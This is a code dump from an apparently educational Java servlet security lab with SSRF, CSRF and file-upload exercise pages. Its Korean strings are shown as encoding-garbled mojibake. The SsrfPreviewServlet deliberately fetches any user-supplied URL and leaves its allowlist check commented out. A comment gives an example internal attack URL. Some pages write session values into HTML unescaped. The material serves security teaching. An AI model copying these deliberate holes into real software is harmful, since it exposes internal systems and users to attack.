        out.println("    border-left: 5px solid #0b78b6;");
        out.println("    border-radius: 8px;");
        out.println("    color: #333;");
        out.println("}");
        out.println(".footer-note {");
        out.println("    margin-top: 28px;");
        out.println("    padding-top: 18px;");
        out.println("    border-top: 1px solid #eceff2;");
        out.println("    color: #666;");
        out.println("    font-size: 13px;");
        out.println("}");
        out.println("@media (max-width: 700px) {");
        out.println("    .title { font-size: 28px; }");
        out.println("    .summary { font-size: 16px; }");
        out.println("    .article-card { padding: 24px 20px; }");
        out.println("    .hero-image { height: 240px; }");
        out.println("    .hero-image .hero-main { font-size: 34px; }");
        out.println("}");
        out.println("</style>");

        out.println("</head>");
        out.println("<body>");

        out.println("<div class='top-header'>");
        out.println("    <div class='top-header-inner'>");
        out.println("        <div class='logo'>OpenTech Daily</div>");
        out.println("        <div class='menu'>");
        out.println("            <span>?뺤튂</span>");
        out.println("            <span>寃쎌젣</span>");
        out.println("            <span>IT/怨쇳븰</span>");
        out.println("            <span>援?젣</span>");
        out.println("        </div>");
        out.println("    </div>");
        out.println("</div>");

        out.println("<div class='container'>");
        out.println("    <div class='article-card'>");

        out.println("        <div class='category'>IT/怨쇳븰</div>");
        out.println("        <h1 class='title'>?ㅽ뵂AI 蹂댁븞 ?곌뎄, 湲곗뾽???앹꽦??AI ?쒕퉬???덉젙??媛뺥솕??二쇰ぉ</h1>");

        out.println("        <div class='summary'>");
        out.println(
                "            援?궡??湲곗뾽?ㅼ씠 ?앹꽦??AI 湲곗닠???ㅼ뼇???낅Т???꾩엯?섎㈃?? ?쒕퉬???덉쭏肉??꾨땲??蹂댁븞 ?꾪삊 ??묎낵 ?덉쟾???댁쁺 泥닿퀎 援ъ텞??以묒슂?깆씠 鍮좊Ⅴ寃?而ㅼ?怨??덈떎.");
        out.println("        </div>");

        out.println("        <div class='meta'>");
        out.println("            <span class='reporter'>源誘쇱? 湲곗옄</span> | ?낅젰 2026.07.02 10:40 | ?섏젙 2026.07.02 11:15");
        out.println("        </div>");

        out.println("        <div class='hero-image'>");
        out.println("            <div class='hero-main'>AI SECURITY</div>");
        out.println("            <div class='hero-sub'>?앹꽦??AI ?쒕퉬???덉젙?굿룸낫??????댁뒋 遺??/div>");
        out.println("        </div>");
        out.println("        <div class='caption'>湲곗뾽?ㅼ씠 ?앹꽦??AI ?쒕퉬?ㅻ? ?꾩엯?섎뒗 怨쇱젙?먯꽌 蹂댁븞 寃利앷낵 ?댁쁺 ?덉젙???뺣낫媛 ?듭떖 怨쇱젣濡??좎삤瑜닿퀬 ?덈떎.</div>");

        out.println("        <div class='article-body'>");
        out.println(
                "            <p>?앹꽦??AI 湲곕컲 ?쒕퉬?ㅺ? 怨좉컼 ?곷떞, 臾몄꽌 ?먮룞?? 寃??蹂댁“, ?낅Т 吏?????ㅼ뼇???곸뿭?쇰줈 鍮좊Ⅴ寃??뺤궛?섎㈃??湲곗뾽?ㅼ? 湲곕뒫 寃쎌웳怨??④퍡 ?덉쟾???쒕퉬???댁쁺 泥닿퀎 留덈젴??吏묒쨷?섍퀬 ?덈떎.</p>");

        out.println(
                "            <p>?뱁엳 ?꾨＼?꾪듃 湲곕컲 ?쒕퉬?ㅻ뒗 湲곗〈 ???쒕퉬?ㅼ? ?щ━ ?낅젰 ?곗씠?곗쓽 ?뺥깭媛 ?먯쑀濡?퀬, ?몃? 肄섑뀗痢좎? ?곌껐?섎뒗 寃쎌슦媛 留롮븘 湲곗〈 蹂댁븞 ?뺤콉留뚯쑝濡쒕뒗 異⑸텇?섏? ?딅떎??吏?곸씠 ?섏삩?? ???뚮Ц???쒕퉬???ъ뾽?먮뱾? ?낆꽦 ?낅젰 ?먯?, 誘쇨컧?뺣낫 ?몄텧 諛⑹?, ?대? ?쒖뒪???묎렐 ?듭젣? 媛숈? 蹂댁븞 ?듭젣瑜?媛뺥솕?섎뒗 異붿꽭??</p>");

        out.println("            <div class='highlight-box'>");
        out.println("                ?낃퀎 愿怨꾩옄???쒖깮?깊삎 AI ?쒕퉬?ㅻ뒗 ?몄쓽?깃낵 ?곸떊?깅쭔?쇱씠?? ?덉쟾???댁쁺 援ъ“? 蹂댁븞 ???泥닿퀎瑜??④퍡 ?ㅺ퀎?섎뒗 寃껋씠 以묒슂?섎떎?앷퀬 留먰뻽??");
        out.println("            </div>");

        out.println(
                "            <p>?꾨Ц媛?ㅼ? ?뱁엳 ?몃? ?낅젰??泥섎━?섎뒗 湲곕뒫?먯꽌 ?쒕쾭媛 ?대? ?먯썝???묎렐?????덈뒗 寃쎌슦, ?덉긽移?紐삵븳 痍⑥빟?먯쑝濡??댁뼱吏????덈떎怨??ㅻ챸?쒕떎. ?댁뿉 ?곕씪 留곹겕 誘몃━蹂닿린, ?뚯씪 泥섎━, API ?곕룞怨?媛숈? 湲곕뒫?먯꽌???낅젰媛?寃利앷낵 ?묎렐 ?쒖뼱媛 ?꾩닔?곸씠?쇨퀬 議곗뼵?쒕떎.</p>");

        out.println("            <p>?쒗렪 湲곗뾽?ㅼ? ?쒕퉬???꾩엯 珥덇린遺??媛쒕컻 ?④퀎 蹂댁븞 ?먭?怨??댁쁺 ?④퀎 紐⑤땲?곕쭅???④퍡 ?곸슜???덉젙?깆쓣 ?믪씠?ㅻ뒗 ?吏곸엫??蹂댁씠怨??덈떎.</p>");
        out.println("        </div>");

        out.println("        <div class='footer-note'>");
        out.println("            ??蹂??섏씠吏??留곹겕 誘몃━蹂닿린 ?ㅼ뒿??怨듦컻 ?섏씠吏?낅땲??");
        out.println("        </div>");

        out.println("    </div>");
        out.println("</div>");

        out.println("</body>");
        out.println("</html>");
    }
}
```

## D:\security-lab-work\security-lab\src\main\java\com\example\securitylab\ResetEmailServlet.java
```java
package com.example.securitylab;

import java.io.IOException;

import javax.servlet.ServletException;
import javax.servlet.annotation.WebServlet;
import javax.servlet.http.HttpServlet;
import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import javax.servlet.http.HttpSession;

@WebServlet("/csrf/reset-email")
public class ResetEmailServlet extends HttpServlet {

    @Override
    protected void doPost(HttpServletRequest request, HttpServletResponse response)
            throws ServletException, IOException {

        HttpSession session = request.getSession(false);

        if (session == null || session.getAttribute("userId") == null) {
            response.sendRedirect(request.getContextPath() + "/login.jsp");
            return;
        }

        String userId = (String) session.getAttribute("userId");

        UserProfileRepository.resetEmail(userId);

        response.sendRedirect(request.getContextPath() + "/csrf/profile");
    }
}
```

## D:\security-lab-work\security-lab\src\main\java\com\example\securitylab\SsrfLabServlet.java
```java
package com.example.securitylab;

import java.io.IOException;
import java.io.PrintWriter;

import javax.servlet.ServletException;
import javax.servlet.annotation.WebServlet;
import javax.servlet.http.HttpServlet;
import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import javax.servlet.http.HttpSession;

@WebServlet("/ssrf/lab")
public class SsrfLabServlet extends HttpServlet {

    @Override
    protected void doGet(HttpServletRequest request, HttpServletResponse response)
            throws ServletException, IOException {

        response.setContentType("text/html; charset=UTF-8");

        HttpSession session = request.getSession(false);

        if (session == null || session.getAttribute("userId") == null) {
            response.sendRedirect(request.getContextPath() + "/login.jsp");
            return;
        }

        String userId = (String) session.getAttribute("userId");

        PrintWriter out = response.getWriter();

        out.println("<!DOCTYPE html>");
        out.println("<html lang='ko'>");
        out.println("<head>");
        out.println("<meta charset='UTF-8'>");
        out.println("<title>LinkShare - ??寃뚯떆湲 ?묒꽦</title>");

        out.println("<style>");
        out.println(
                "body { margin: 0; font-family: Arial, 'Malgun Gothic', sans-serif; background: #f4f6f8; color: #222; }");
        out.println(
                ".top-bar { background: #0b78b6; color: white; padding: 22px 40px; font-size: 26px; font-weight: bold; }");
        out.println(".container { max-width: 880px; margin: 40px auto; padding: 0 20px; }");
        out.println(
                ".card { background: white; border-radius: 14px; box-shadow: 0 4px 14px rgba(0,0,0,0.08); padding: 34px; }");
        out.println(
                ".user { display: inline-block; background: #eef6fb; color: #0b5f8f; padding: 8px 14px; border-radius: 20px; font-weight: bold; margin-bottom: 24px; }");
        out.println(".title { margin: 0 0 8px 0; font-size: 30px; }");
        out.println(".subtitle { color: #666; margin: 0 0 32px 0; line-height: 1.6; }");
        out.println(".form-group { margin-bottom: 22px; }");
        out.println("label { display: block; font-weight: bold; margin-bottom: 8px; }");
        out.println(
                "input[type='text'], textarea { width: 100%; box-sizing: border-box; padding: 13px 14px; border: 1px solid #cfd8dc; border-radius: 8px; font-size: 15px; font-family: Arial, 'Malgun Gothic', sans-serif; }");
        out.println("textarea { height: 120px; resize: vertical; line-height: 1.6; }");
        out.println(
                "input:focus, textarea:focus { outline: none; border-color: #0b78b6; box-shadow: 0 0 0 3px rgba(11,120,182,0.12); }");
        out.println(
                ".link-panel { border: 1px solid #d9e2ec; background: #f8fafc; border-radius: 12px; padding: 22px; margin-top: 8px; }");
        out.println(".link-title { font-size: 18px; font-weight: bold; margin-bottom: 8px; }");
        out.println(".link-desc { color: #666; font-size: 14px; line-height: 1.5; margin-bottom: 16px; }");
        out.println(
                ".button-row { display: flex; justify-content: space-between; align-items: center; margin-top: 30px; padding-top: 22px; border-top: 1px solid #e5e8eb; }");
        out.println(
                ".btn { display: inline-block; border: none; border-radius: 8px; padding: 12px 18px; background: #0b78b6; color: white; font-weight: bold; text-decoration: none; cursor: pointer; }");
        out.println(".btn-secondary { background: #6c757d; }");
        out.println("</style>");

        out.println("</head>");
        out.println("<body>");

        out.println("<div class='top-bar'>LinkShare</div>");

        out.println("<div class='container'>");
        out.println("<div class='card'>");

        out.println("<div class='user'>?묒꽦?? " + userId + "</div>");

        out.println("<h1 class='title'>??寃뚯떆湲 ?묒꽦</h1>");
        out.println("<p class='subtitle'>怨듭쑀?섍퀬 ?띠? 留곹겕瑜?泥⑤??섎㈃, 留곹겕???쒕ぉ怨??ㅻ챸??誘몃━蹂닿린 移대뱶濡??앹꽦?⑸땲??</p>");

        out.println("<form action='" + request.getContextPath() + "/ssrf/preview' method='post'>");

        out.println("<div class='form-group'>");
        out.println("<label for='postTitle'>寃뚯떆湲 ?쒕ぉ</label>");
        out.println("<input type='text' id='postTitle' name='postTitle' value='?ㅻ뒛 怨듭쑀??留곹겕'>");
        out.println("</div>");

        out.println("<div class='form-group'>");
        out.println("<label for='postContent'>寃뚯떆湲 ?댁슜</label>");
        out.println("<textarea id='postContent' name='postContent'>愿???덈뒗 ?섏씠吏瑜?怨듭쑀?⑸땲?? ?꾨옒 留곹겕 誘몃━蹂닿린瑜??뺤씤??二쇱꽭??</textarea>");
        out.println("</div>");

        out.println("<div class='link-panel'>");
        out.println("<div class='link-title'>留곹겕 泥⑤?</div>");
        out.println("<div class='link-desc'>?댁뒪, 釉붾줈洹? 臾몄꽌 URL???낅젰?섎㈃ ?쒕쾭媛 ?섏씠吏 ?뺣낫瑜?媛?몄? 誘몃━蹂닿린 移대뱶瑜??앹꽦?⑸땲??</div>");

        out.println("<div class='form-group'>");
        out.println("<label for='url'>URL</label>");
        out.println("<input type='text' id='url' name='url' placeholder='https://example.com/article'>");
        out.println("</div>");

        out.println("</div>");

        out.println("<div class='button-row'>");
        out.println("<a class='btn btn-secondary' href='" + request.getContextPath() + "/home.jsp'>?덉쑝濡?/a>");
        out.println("<button class='btn' type='submit'>留곹겕 誘몃━蹂닿린 ?앹꽦</button>");
        out.println("</div>");

        out.println("</form>");

        out.println("</div>");
        out.println("</div>");

        out.println("</body>");
        out.println("</html>");
    }
}
```

## D:\security-lab-work\security-lab\src\main\java\com\example\securitylab\SsrfPreviewServlet.java
```java
package com.example.securitylab;

import java.io.BufferedReader;
import java.io.IOException;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.PrintWriter;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

import javax.servlet.ServletException;
import javax.servlet.annotation.WebServlet;
import javax.servlet.http.HttpServlet;
import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import javax.servlet.http.HttpSession;

@WebServlet("/ssrf/preview")
public class SsrfPreviewServlet extends HttpServlet {

    @Override
    protected void doPost(HttpServletRequest request, HttpServletResponse response)
            throws ServletException, IOException {

        request.setCharacterEncoding("UTF-8");
        response.setContentType("text/html; charset=UTF-8");

        HttpSession session = request.getSession(false);

        if (session == null || session.getAttribute("userId") == null) {
            response.sendRedirect(request.getContextPath() + "/login.jsp");
            return;
        }

        String targetUrl = request.getParameter("url");

        if (targetUrl == null || targetUrl.trim().isEmpty()) {
            response.sendError(HttpServletResponse.SC_BAD_REQUEST, "URL 媛믪씠 ?꾩슂?⑸땲??");
            return;
        }

        /*
         * [?쒗걧?댁퐫???곸슜 ?꾩튂]
         *
         * ?꾨옒 URL 寃利?肄붾뱶瑜?異붽??섎㈃ SSRF 怨듦꺽??李⑤떒?????덈떎.
         *
         * if (!isAllowedUrl(targetUrl)) {
         * showForbiddenPage(request, response, targetUrl);
         * return;
         * }
         */

        /*
         * [痍⑥빟 肄붾뱶 ?꾩튂]
         *
         * 臾몄젣??
         * ?ъ슜?먭? ?낅젰??URL??寃利앺븯吏 ?딄퀬 ?쒕쾭媛 吏곸젒 ?붿껌?쒕떎.
         *
         * ?뺤긽 URL:
         * http://localhost:8080/security-lab/ssrf/public-news
         *
         * 怨듦꺽 URL:
         * http://internal-admin/admin-status.html
         */
        FetchResult result = fetchUrl(targetUrl);

        boolean isInternalLeak = result.body.contains("INTERNAL-BACKUP-2026")
                || result.body.contains("FAKE_DB_PASSWORD_FOR_LAB")
                || targetUrl.contains("internal-admin");

        PreviewData preview = parsePreviewData(result.body);

        PrintWriter out = response.getWriter();

        out.println("<!DOCTYPE html>");
        out.println("<html lang='ko'>");
        out.println("<head>");
        out.println("<meta charset='UTF-8'>");
        out.println("<title>LinkShare - 留곹겕 誘몃━蹂닿린</title>");
        out.println("<style>");

        out.println(
                "body { margin: 0; font-family: Arial, 'Malgun Gothic', sans-serif; background: #f4f6f8; color: #222; }");
        out.println(
                ".top-bar { background: #0b78b6; color: white; padding: 22px 40px; font-size: 26px; font-weight: bold; }");
        out.println(".container { max-width: 1100px; margin: 40px auto; padding: 0 20px; }");
        out.println(
                ".card { background: white; border-radius: 14px; box-shadow: 0 4px 14px rgba(0,0,0,0.08); padding: 34px; }");
        out.println(
                ".section-title { font-size: 24px; margin: 24px 0 16px 0; border-left: 6px solid #0b78b6; padding-left: 12px; }");
        out.println(
                ".url-box { background: #f8fafc; border: 1px solid #e1e7ec; border-radius: 10px; padding: 14px 16px; word-break: break-all; font-family: Consolas, monospace; color: #0b5f8f; }");

        out.println(
                ".preview-card { display: flex; gap: 20px; background: #ffffff; border: 1px solid #d9e2ec; border-radius: 14px; overflow: hidden; margin-top: 16px; }");
        out.println(
                ".preview-image { width: 210px; min-height: 180px; display: flex; align-items: center; justify-content: center; font-size: 48px; font-weight: bold; color: white; background: #0b78b6; }");
        out.println(".preview-body { padding: 24px; flex: 1; }");
        out.println(
                ".preview-label { display: inline-block; padding: 6px 10px; border-radius: 20px; background: #eef6fb; color: #0b5f8f; font-weight: bold; font-size: 13px; margin-bottom: 12px; }");
        out.println(".preview-title { font-size: 26px; font-weight: bold; margin-bottom: 12px; }");
        out.println(".preview-desc { color: #555; line-height: 1.6; margin-bottom: 16px; }");
        out.println(
                ".preview-url { font-family: Consolas, monospace; color: #666; font-size: 14px; word-break: break-all; }");

        out.println(
                ".leak-warning { margin-top: 24px; padding: 18px 20px; border-radius: 10px; background: #fff1f0; border: 1px solid #ffccc7; color: #cf1322; font-size: 18px; font-weight: bold; }");
        out.println(
                ".normal-alert { margin-top: 24px; padding: 18px 20px; border-radius: 10px; background: #f6ffed; border: 1px solid #b7eb8f; color: #237804; font-size: 18px; font-weight: bold; }");

        out.println(
                ".leaked-frame-wrap { margin-top: 18px; border: 2px solid #cf1322; border-radius: 12px; overflow: hidden; background: #111827; }");
        out.println(
                ".leaked-frame-header { background: #cf1322; color: white; padding: 12px 16px; font-weight: bold; }");
        out.println(".leaked-frame { width: 100%; height: 720px; border: none; background: white; display: block; }");

        out.println(".nav { margin-top: 28px; padding-top: 22px; border-top: 1px solid #e5e8eb; }");
        out.println(
                ".nav a { display: inline-block; padding: 10px 16px; border-radius: 8px; background: #0b78b6; color: white; text-decoration: none; font-weight: bold; margin-right: 8px; }");
        out.println(".nav a.secondary { background: #6c757d; }");
        out.println(
                "@media (max-width: 750px) { .preview-card { flex-direction: column; } .preview-image { width: 100%; min-height: 120px; } .leaked-frame { height: 620px; } }");

        out.println("</style>");
        out.println("</head>");
        out.println("<body>");

        out.println("<div class='top-bar'>LinkShare - 留곹겕 誘몃━蹂닿린</div>");

        out.println("<div class='container'>");
        out.println("<div class='card'>");

        out.println("<h2 class='section-title'>?붿껌 URL</h2>");
        out.println("<div class='url-box'>" + escapeHtml(targetUrl) + "</div>");

        if (isInternalLeak) {
            out.println("<h2 class='section-title'>?쒕쾭媛 媛?몄삩 ?대? ?묐떟</h2>");
            out.println("<div class='leaked-frame-wrap'>");
            out.println("<div class='leaked-frame-header'>INTERNAL RESPONSE RENDERED BY WEB-APP SERVER</div>");
            out.println("<iframe class='leaked-frame' srcdoc=\"" + escapeHtmlAttribute(result.body) + "\"></iframe>");
            out.println("</div>");

            out.println("<div class='leak-warning'>");
            out.println("怨듦꺽 ?깃났: 釉뚮씪?곗?濡?吏곸젒 ?묎렐?????녿뒗 ?대? 愿由ъ옄 ??쒕낫?쒓? ?쒕쾭瑜??듯빐 ?몄텧?섏뿀?듬땲??");
            out.println("</div>");
        } else {
            out.println("<h2 class='section-title'>?뱁럹?댁? 誘몃━蹂닿린</h2>");

            out.println("<div class='preview-card'>");
            out.println("<div class='preview-image'>NEWS</div>");
            out.println("<div class='preview-body'>");
            out.println("<div class='preview-label'>怨듦컻 ?섏씠吏</div>");
            out.println("<div class='preview-title'>" + escapeHtml(preview.title) + "</div>");
            out.println("<div class='preview-desc'>" + escapeHtml(preview.description) + "</div>");
            out.println("<div class='preview-url'>" + escapeHtml(targetUrl) + "</div>");
            out.println("</div>");
            out.println("</div>");

            out.println("<div class='normal-alert'>");
            out.println("?뺤긽 誘몃━蹂닿린: 怨듦컻 ?섏씠吏???쒕ぉ怨??ㅻ챸??誘몃━蹂닿린 移대뱶濡?異쒕젰?섏뿀?듬땲??");
            out.println("</div>");
        }

        out.println("<div class='nav'>");
        out.println("<a href='" + request.getContextPath() + "/ssrf/lab'>寃뚯떆湲 ?묒꽦?쇰줈</a>");
        out.println("<a class='secondary' href='" + request.getContextPath() + "/home.jsp'>?덉쑝濡?/a>");
        out.println("</div>");

        out.println("</div>");
        out.println("</div>");

        out.println("</body>");
        out.println("</html>");
    }

    private FetchResult fetchUrl(String targetUrl) throws IOException {
        URL url = new URL(targetUrl);
        HttpURLConnection connection = (HttpURLConnection) url.openConnection();

        connection.setRequestMethod("GET");
        connection.setConnectTimeout(3000);
        connection.setReadTimeout(3000);

        int statusCode = connection.getResponseCode();

        InputStream stream;

        if (statusCode >= 400) {
            stream = connection.getErrorStream();
        } else {
            stream = connection.getInputStream();
        }

        String body = readStream(stream);

        connection.disconnect();

        return new FetchResult(statusCode, body);
    }

    /*
     * [諛⑹뼱??蹂댁“ 硫붿꽌??
     *
     * ?꾩옱???몄텧?섏? ?딅뒗??
     * ?쒗걧?댁퐫???곸슜 ?④퀎?먯꽌 doPost() ?곷떒??二쇱꽍 泥섎━??if臾몄쓣 ?쒖꽦?뷀븯硫??ъ슜?쒕떎.
     */
    private boolean isAllowedUrl(String targetUrl) {
        return "http://localhost:8080/security-lab/ssrf/public-news".equals(targetUrl);
    }

    private void showForbiddenPage(HttpServletRequest request, HttpServletResponse response, String targetUrl)
            throws IOException {

        response.setStatus(HttpServletResponse.SC_FORBIDDEN);

        PrintWriter out = response.getWriter();

        out.println("<!DOCTYPE html>");
        out.println("<html lang='ko'>");
        out.println("<head>");
        out.println("<meta charset='UTF-8'>");
        out.println("<title>SSRF 諛⑹뼱 ?깃났</title>");
        out.println("<style>");
        out.println(
                "body { margin: 0; font-family: Arial, 'Malgun Gothic', sans-serif; background: #f4f6f8; color: #222; }");
        out.println(
                ".top-bar { background: #cf1322; color: white; padding: 22px 40px; font-size: 26px; font-weight: bold; }");
        out.println(".container { max-width: 900px; margin: 40px auto; padding: 0 20px; }");
        out.println(
                ".card { background: white; border-radius: 12px; box-shadow: 0 4px 14px rgba(0,0,0,0.08); padding: 32px; }");
        out.println(
                ".forbidden { padding: 20px; border-radius: 10px; background: #fff1f0; border: 1px solid #ffccc7; color: #cf1322; font-size: 18px; font-weight: bold; }");
        out.println(
                ".url-box { margin-top: 16px; background: #f8fafc; border: 1px solid #e1e7ec; border-radius: 10px; padding: 16px 18px; word-break: break-all; }");
        out.println(".nav { margin-top: 28px; }");
        out.println(
                ".nav a { display: inline-block; padding: 10px 16px; border-radius: 8px; background: #0b78b6; color: white; text-decoration: none; font-weight: bold; }");
        out.println("</style>");
        out.println("</head>");
        out.println("<body>");

        out.println("<div class='top-bar'>403 Forbidden</div>");
        out.println("<div class='container'>");
        out.println("<div class='card'>");

        out.println("<div class='forbidden'>?덉슜?섏? ?딆? URL?낅땲??</div>");
        out.println("<p><strong>諛⑹뼱 ?깃났:</strong> allowlist???깅줉?섏? ?딆? ?대? URL ?붿껌??李⑤떒?덉뒿?덈떎.</p>");
        out.println("<div class='url-box'>" + escapeHtml(targetUrl) + "</div>");

        out.println("<div class='nav'>");
        out.println("<a href='" + request.getContextPath() + "/ssrf/lab'>寃뚯떆湲 ?묒꽦?쇰줈</a>");
        out.println("</div>");

        out.println("</div>");
        out.println("</div>");

        out.println("</body>");
        out.println("</html>");
    }

    private PreviewData parsePreviewData(String html) {
        String title = extractFirstMatch(html, "<title>(.*?)</title>");
        String description = extractFirstMatch(html,
                "<meta\\s+name=['\"]description['\"]\\s+content=['\"](.*?)['\"]\\s*/?>");
        String heading = extractFirstMatch(html, "<h1[^>]*>(.*?)</h1>");

        if (title.isEmpty()) {
            title = heading;
        }

        if (description.isEmpty()) {
            description = heading;
        }

        if (title.isEmpty()) {
            title = "?쒕ぉ ?놁쓬";
        }

        if (description.isEmpty()) {
            description = "?ㅻ챸 ?뺣낫瑜?李얠쓣 ???놁뒿?덈떎.";
        }

        return new PreviewData(title, description);
    }

    private String extractFirstMatch(String text, String regex) {
        if (text == null) {
            return "";
        }

        Pattern pattern = Pattern.compile(regex, Pattern.CASE_INSENSITIVE | Pattern.DOTALL);
        Matcher matcher = pattern.matcher(text);

        if (matcher.find()) {
            return stripHtml(matcher.group(1)).trim();
        }

        return "";
    }

    private String stripHtml(String text) {
        if (text == null) {
            return "";
        }

        return text.replaceAll("<[^>]*>", "").trim();
    }

    private String readStream(InputStream stream) throws IOException {
        if (stream == null) {
            return "";
        }

        StringBuilder sb = new StringBuilder();

        try (BufferedReader reader = new BufferedReader(new InputStreamReader(stream, "UTF-8"))) {
            String line;

            while ((line = reader.readLine()) != null) {
                sb.append(line).append("\n");
            }
        }

        return sb.toString();
    }

    private String escapeHtml(String text) {
        if (text == null) {
            return "";
        }

        return text.replace("&", "&amp;")
                .replace("<", "&lt;")
                .replace(">", "&gt;")
                .replace("\"", "&quot;");
    }

    private String escapeHtmlAttribute(String text) {
        if (text == null) {
            return "";
        }

        return text.replace("&", "&amp;")
                .replace("\"", "&quot;")
                .replace("'", "&#39;")
                .replace("<", "&lt;")
                .replace(">", "&gt;");
    }

    private static class FetchResult {
        private int statusCode;
        private String body;

        private FetchResult(int statusCode, String body) {
            this.statusCode = statusCode;
            this.body = body;
        }
    }

    private static class PreviewData {
        private String title;
        private String description;

        private PreviewData(String title, String description) {
            this.title = title;
            this.description = description;
        }
    }
}
```

## D:\security-lab-work\security-lab\src\main\java\com\example\securitylab\UploadLabServlet.java
```java
package com.example.securitylab;

import java.io.IOException;
import java.io.PrintWriter;

import javax.servlet.ServletException;
import javax.servlet.annotation.WebServlet;
import javax.servlet.http.HttpServlet;
import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import javax.servlet.http.HttpSession;

@WebServlet("/upload/lab")
public class UploadLabServlet extends HttpServlet {

    @Override
    protected void doGet(HttpServletRequest request, HttpServletResponse response)
            throws ServletException, IOException {

        response.setContentType("text/html; charset=UTF-8");

        HttpSession session = request.getSession(false);

        if (session == null || session.getAttribute("userId") == null) {
            response.sendRedirect(request.getContextPath() + "/login.jsp");
            return;
        }

        String userId = (String) session.getAttribute("userId");
        String profileImageUrl = (String) session.getAttribute("profileImageUrl");

        PrintWriter out = response.getWriter();

        out.println("<!DOCTYPE html>");
        out.println("<html lang='ko'>");
        out.println("<head>");
        out.println("<meta charset='UTF-8'>");
        out.println("<title>?꾨줈???대?吏 蹂寃?/title>");

        out.println("<style>");
        out.println(
                "body { margin: 0; font-family: Arial, 'Malgun Gothic', sans-serif; background: #f4f6f8; color: #222; }");
        out.println(
                ".top-bar { background: #0b78b6; color: white; padding: 22px 40px; font-size: 26px; font-weight: bold; }");
        out.println(".container { max-width: 850px; margin: 40px auto; padding: 0 20px; }");
        out.println(
                ".card { background: white; border-radius: 14px; box-shadow: 0 4px 14px rgba(0,0,0,0.08); padding: 34px; }");
        out.println(
                ".badge { display: inline-block; background: #eef6fb; color: #0b5f8f; padding: 8px 14px; border-radius: 20px; font-weight: bold; margin-bottom: 24px; }");
        out.println(".title { margin: 0 0 8px 0; font-size: 30px; }");
        out.println(".subtitle { color: #666; line-height: 1.6; margin-bottom: 30px; }");
        out.println(
                ".profile-area { display: flex; gap: 26px; align-items: center; padding: 24px; background: #f8fafc; border: 1px solid #e1e7ec; border-radius: 12px; margin-bottom: 28px; }");
        out.println(
                ".avatar { width: 130px; height: 130px; border-radius: 50%; background: #dbeafe; border: 1px solid #c7dff5; display: flex; align-items: center; justify-content: center; color: #0b5f8f; font-size: 34px; font-weight: bold; overflow: hidden; }");
        out.println(".avatar img { width: 100%; height: 100%; object-fit: cover; }");
        out.println(".profile-meta { line-height: 1.8; }");
        out.println(".profile-meta strong { font-size: 20px; }");
        out.println(
                ".section-title { font-size: 22px; margin: 28px 0 16px 0; border-left: 6px solid #0b78b6; padding-left: 12px; }");
        out.println(
                ".upload-panel { border: 1px solid #d9e2ec; background: #ffffff; border-radius: 12px; padding: 24px; }");
        out.println(
                "input[type='file'] { width: 100%; box-sizing: border-box; padding: 12px; border: 1px solid #cfd8dc; border-radius: 8px; background: #f8fafc; }");
        out.println(".hint { margin-top: 10px; color: #666; font-size: 14px; }");
        out.println(
                ".button-row { display: flex; justify-content: space-between; align-items: center; margin-top: 30px; padding-top: 22px; border-top: 1px solid #e5e8eb; }");
        out.println(
                ".btn { display: inline-block; border: none; border-radius: 8px; padding: 12px 18px; background: #0b78b6; color: white; font-weight: bold; text-decoration: none; cursor: pointer; }");
        out.println(".btn-secondary { background: #6c757d; }");
        out.println("</style>");

        out.println("</head>");
        out.println("<body>");

        out.println("<div class='top-bar'>Profile Settings</div>");

        out.println("<div class='container'>");
        out.println("<div class='card'>");

        out.println("<div class='badge'>?꾩옱 濡쒓렇???ъ슜?? " + userId + "</div>");

        out.println("<h1 class='title'>?꾨줈???대?吏 蹂寃?/h1>");
        out.println("<p class='subtitle'>?ъ슜???꾨줈?꾩뿉 ?쒖떆???대?吏瑜??낅줈?쒗빀?덈떎. ?쇰컲 ?쒕퉬?ㅼ뿉?쒕뒗 jpg, png 媛숈? ?대?吏 ?뚯씪留??덉슜?섏뼱???⑸땲??</p>");

        out.println("<div class='profile-area'>");
        out.println("<div class='avatar'>");

        if (profileImageUrl == null || profileImageUrl.isEmpty()) {
            out.println(userId.substring(0, 1).toUpperCase());
        } else {
            out.println("<img src='" + profileImageUrl + "' alt='profile image'>");
        }

        out.println("</div>");
        out.println("<div class='profile-meta'>");
        out.println("<strong>" + userId + "</strong><br>");
        out.println("?꾨줈???대?吏 ?곹깭: " + (profileImageUrl == null ? "湲곕낯 ?대?吏 ?ъ슜 以? : "?ъ슜???낅줈???대?吏 ?곸슜??));
        out.println("</div>");
        out.println("</div>");

        out.println("<h2 class='section-title'>?대?吏 ?낅줈??/h2>");
        out.println("<div class='upload-panel'>");
        out.println("<form action='" + request.getContextPath()
                + "/profile/upload' method='post' enctype='multipart/form-data'>");
        out.println("<input type='file' name='file'>");
        out.println("<div class='hint'>沅뚯옣 ?뺤떇: jpg, jpeg, png, gif</div>");

        out.println("<div class='button-row'>");
        out.println("<a class='btn btn-secondary' href='" + request.getContextPath() + "/home.jsp'>?덉쑝濡?/a>");
        out.println("<button class='btn' type='submit'>?꾨줈???대?吏 ?낅줈??/button>");
        out.println("</div>");

        out.println("</form>");
        out.println("</div>");

        out.println("</div>");
        out.println("</div>");

        out.println("</body>");
        out.println("</html>");
    }
}
```

## D:\security-lab-work\security-lab\src\main\java\com\example\securitylab\UserProfileRepository.java
```java
package com.example.securitylab;

import java.util.HashMap;
import java.util.Map;

public class UserProfileRepository {

    private static final Map<String, String> EMAILS = new HashMap<>();

    static {
        EMAILS.put("alice", "alice@test.com");
        EMAILS.put("bob", "bob@test.com");
    }

    public static String getEmail(String userId) {
        return EMAILS.get(userId);
    }

    public static void updateEmail(String userId, String newEmail) {
        EMAILS.put(userId, newEmail);
    }

    public static void resetEmail(String userId) {
        if ("alice".equals(userId)) {
            EMAILS.put("alice", "alice@test.com");
        } else if ("bob".equals(userId)) {
            EMAILS.put("bob", "bob@test.com");
        }
    }
}
```
